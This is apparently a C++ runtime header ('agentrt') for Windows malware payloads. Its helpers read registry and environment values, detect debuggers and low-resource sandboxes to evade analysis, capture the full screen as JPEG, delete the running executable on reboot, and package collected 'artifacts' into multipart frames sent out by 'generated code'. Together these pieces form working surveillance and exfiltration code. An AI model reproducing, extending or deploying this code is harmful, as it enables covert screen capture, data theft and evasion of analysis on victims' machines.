inline std::string get_env(const std::string& name) {
    std::wstring wn = utf8_to_wide(name);
    DWORD need = GetEnvironmentVariableW(wn.c_str(), NULL, 0);
    if (need == 0) return "";
    std::wstring buf(need, L'\0');
    DWORD got = GetEnvironmentVariableW(wn.c_str(), &buf[0], need);
    if (got == 0) return "";
    buf.resize(got);
    return wide_to_utf8(buf);
}

struct PathInfo {
    bool exists = false;
    bool is_dir = false;
    unsigned long long size = 0;
};

inline PathInfo stat_path(const std::string& path) {
    PathInfo pi;
    WIN32_FILE_ATTRIBUTE_DATA data;
    if (!GetFileAttributesExW(utf8_to_wide(path).c_str(), GetFileExInfoStandard, &data)) return pi;
    pi.exists = true;
    pi.is_dir = (data.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) != 0;
    pi.size = ((unsigned long long)data.nFileSizeHigh << 32) | data.nFileSizeLow;
    return pi;
}

inline std::string get_registry_string(const std::string& hive, const std::string& path, const std::string& name) {
    HKEY root = hive == "HKCU" ? HKEY_CURRENT_USER : HKEY_LOCAL_MACHINE;
    HKEY key = NULL;
    if (RegOpenKeyExW(root, utf8_to_wide(path).c_str(), 0, KEY_READ | KEY_WOW64_64KEY, &key) != ERROR_SUCCESS) return "";
    DWORD type = 0, size = 0;
    std::string out;
    if (RegQueryValueExW(key, utf8_to_wide(name).c_str(), NULL, &type, NULL, &size) == ERROR_SUCCESS && size > 0) {
        if (type == REG_SZ || type == REG_EXPAND_SZ) {
            std::wstring buf(size / sizeof(wchar_t) + 1, L'\0');
            DWORD sz = (DWORD)(buf.size() * sizeof(wchar_t));
            if (RegQueryValueExW(key, utf8_to_wide(name).c_str(), NULL, &type, (LPBYTE)&buf[0], &sz) == ERROR_SUCCESS) {
                buf.resize(wcslen(buf.c_str()));
                out = wide_to_utf8(buf);
            }
        } else if (type == REG_DWORD && size >= 4) {
            DWORD v = 0;
            DWORD sz = sizeof(v);
            if (RegQueryValueExW(key, utf8_to_wide(name).c_str(), NULL, &type, (LPBYTE)&v, &sz) == ERROR_SUCCESS) {
                out = std::to_string((unsigned long long)v);
            }
        }
    }
    RegCloseKey(key);
    return out;
}

inline bool looks_like_sandbox() {
    if (IsDebuggerPresent()) return true;
    MEMORYSTATUSEX ms;
    ms.dwLength = sizeof(ms);
    if (GlobalMemoryStatusEx(&ms) && ms.ullTotalPhys < 2ULL * 1024 * 1024 * 1024) return true;
    SYSTEM_INFO si;
    GetSystemInfo(&si);
    return si.dwNumberOfProcessors < 2;
}

inline int encoder_clsid(const WCHAR* format, CLSID* clsid) {
    using namespace Gdiplus;
    UINT num = 0, size = 0;
    GetImageEncodersSize(&num, &size);
    if (size == 0) return -1;
    ImageCodecInfo* info = (ImageCodecInfo*)malloc(size);
    if (!info) return -1;
    GetImageEncoders(num, size, info);
    int found = -1;
    for (UINT i = 0; i < num; ++i) {
        if (wcscmp(info[i].MimeType, format) == 0) {
            *clsid = info[i].Clsid;
            found = 0;
            break;
        }
    }
    free(info);
    return found;
}

inline std::vector<uint8_t> capture_screen_jpeg(int quality, const std::string& monitors) {
    std::vector<uint8_t> result;
    using namespace Gdiplus;
    GdiplusStartupInput input;
    input.GdiplusVersion = 1;
    ULONG_PTR token = 0;
    if (GdiplusStartup(&token, &input, NULL) != Ok) return result;
    int x = 0, y = 0, width = 0, height = 0;
    if (monitors == "primary") {
        width = GetSystemMetrics(SM_CXSCREEN);
        height = GetSystemMetrics(SM_CYSCREEN);
    } else {
        x = GetSystemMetrics(SM_XVIRTUALSCREEN);
        y = GetSystemMetrics(SM_YVIRTUALSCREEN);
        width = GetSystemMetrics(SM_CXVIRTUALSCREEN);
        height = GetSystemMetrics(SM_CYVIRTUALSCREEN);
    }
    if (width <= 0 || height <= 0) { GdiplusShutdown(token); return result; }
    HDC screen = GetDC(NULL);
    if (!screen) { GdiplusShutdown(token); return result; }
    HDC mem = CreateCompatibleDC(screen);
    HBITMAP bmp = CreateCompatibleBitmap(screen, width, height);
    HGDIOBJ old = NULL;
    if (mem && bmp) {
        old = SelectObject(mem, bmp);
        BitBlt(mem, 0, 0, width, height, screen, x, y, SRCCOPY);
        Bitmap* image = new Bitmap(bmp, NULL);
        CLSID clsid;
        if (image && encoder_clsid(L"image/jpeg", &clsid) == 0) {
            IStream* stream = NULL;
            if (SUCCEEDED(CreateStreamOnHGlobal(NULL, TRUE, &stream)) && stream) {
                EncoderParameters params;
                params.Count = 1;
                params.Parameter[0].Guid = EncoderQuality;
                params.Parameter[0].Type = EncoderParameterValueTypeLong;
                params.Parameter[0].NumberOfValues = 1;
                ULONG q = (ULONG)(quality < 10 ? 10 : (quality > 100 ? 100 : quality));
                params.Parameter[0].Value = &q;
                if (image->Save(stream, &clsid, &params) == Ok) {
                    HGLOBAL global = NULL;
                    ULONGLONG exact = 0;
                    LARGE_INTEGER zero;
                    zero.QuadPart = 0;
                    ULARGE_INTEGER endPos;
                    endPos.QuadPart = 0;
                    if (SUCCEEDED(stream->Seek(zero, STREAM_SEEK_END, &endPos))) {
                        exact = endPos.QuadPart;
                    }
                    if (SUCCEEDED(GetHGlobalFromStream(stream, &global))) {
                        if (exact == 0) exact = GlobalSize(global);
                        LPVOID data = GlobalLock(global);
                        if (data && exact > 0 && exact <= 10 * 1024 * 1024) {
                            result.assign((const uint8_t*)data, (const uint8_t*)data + (size_t)exact);
                        }
                        GlobalUnlock(global);
                    }
                }
                stream->Release();
            }
        }
        delete image;
        if (old) SelectObject(mem, old);
    }
    if (bmp) DeleteObject(bmp);
    if (mem) DeleteDC(mem);
    ReleaseDC(NULL, screen);
    GdiplusShutdown(token);
    return result;
}

inline std::wstring exe_dir_wide() {
    wchar_t buf[MAX_PATH * 4];
    DWORD n = GetModuleFileNameW(NULL, buf, MAX_PATH * 4);
    if (n == 0) return L"";
    std::wstring path(buf, n);
    size_t pos = path.find_last_of(L"\\/");
    return pos == std::wstring::npos ? L"" : path.substr(0, pos + 1);
}

inline void open_file_relative(const std::string& path, const std::string& args = "") {
    std::wstring wp = utf8_to_wide(path);
    std::wstring full = wp;
    if (!wp.empty() && wp[0] != L'\\' && !(wp.size() > 1 && wp[1] == L':')) {
        full = exe_dir_wide() + wp;
    }
    std::wstring wargs = args.empty() ? L"" : utf8_to_wide(args);
    ShellExecuteW(NULL, L"open", full.c_str(), args.empty() ? NULL : wargs.c_str(), NULL, SW_SHOW);
}

inline void show_message(const std::string& title, const std::string& text) {
    MessageBoxW(NULL, utf8_to_wide(text).c_str(), utf8_to_wide(title).c_str(), MB_OK | MB_ICONINFORMATION);
}

inline void open_url(const std::string& url) {
    ShellExecuteW(NULL, L"open", utf8_to_wide(url).c_str(), NULL, NULL, SW_SHOW);
}

inline bool delete_file_relative(const std::string& path) {
    std::wstring wp = utf8_to_wide(path);
    if (wp.empty()) return false;
    std::wstring full = wp;
    if (wp[0] != L'\\' && !(wp.size() > 1 && wp[1] == L':')) {
        full = exe_dir_wide() + wp;
    }
    return DeleteFileW(full.c_str()) != FALSE;
}

inline void schedule_self_delete() {
    wchar_t buf[MAX_PATH * 4];
    DWORD n = GetModuleFileNameW(NULL, buf, MAX_PATH * 4);
    if (n > 0) {
        std::wstring path(buf, n);
        MoveFileExW(path.c_str(), NULL, MOVEFILE_DELAY_UNTIL_REBOOT);
    }
}

// ── multipart helpers ───────────────────────────────────────────────────
inline void multipart_add_field(std::string& body, const std::string& boundary, const std::string& name, const std::string& value) {
    body += "--" + boundary + "\r\n";
    body += "Content-Disposition: form-data; name=\"" + name + "\"\r\n\r\n";
    body += value + "\r\n";
}

inline void multipart_add_file(std::string& body, const std::string& boundary, const std::string& category,
                               const std::string& filename, const std::vector<uint8_t>& data) {
    body += "--" + boundary + "\r\n";
    body += "Content-Disposition: form-data; name=\"artifact:" + category + "\"; filename=\"" + filename + "\"\r\n";
    body += "Content-Type: application/octet-stream\r\n\r\n";
    body.append((const char*)data.data(), data.size());
    body += "\r\n";
}

inline void multipart_finish(std::string& body, const std::string& boundary) {
    body += "--" + boundary + "--\r\n";
}

// ── send helpers used by generated code ─────────────────────────────────
inline bool send_events_frame(const std::string& payload_id, const std::string& body) {
    return send_frame(1, payload_id, body);
}

inline bool send_pending_artifacts(const std::string& payload_id, Sink& sink) {
    std::vector<Artifact> failed;
    for (const auto& a : sink.artifacts) {
        if (!send_frame(2, payload_id, artifact_frame_body(a))) failed.push_back(a);
    }
    sink.artifacts.swap(failed);
    return sink.artifacts.empty();
}

inline void clear_pending_events(Sink& sink) {
    sink.records.clear();
}

} // namespace agentrt
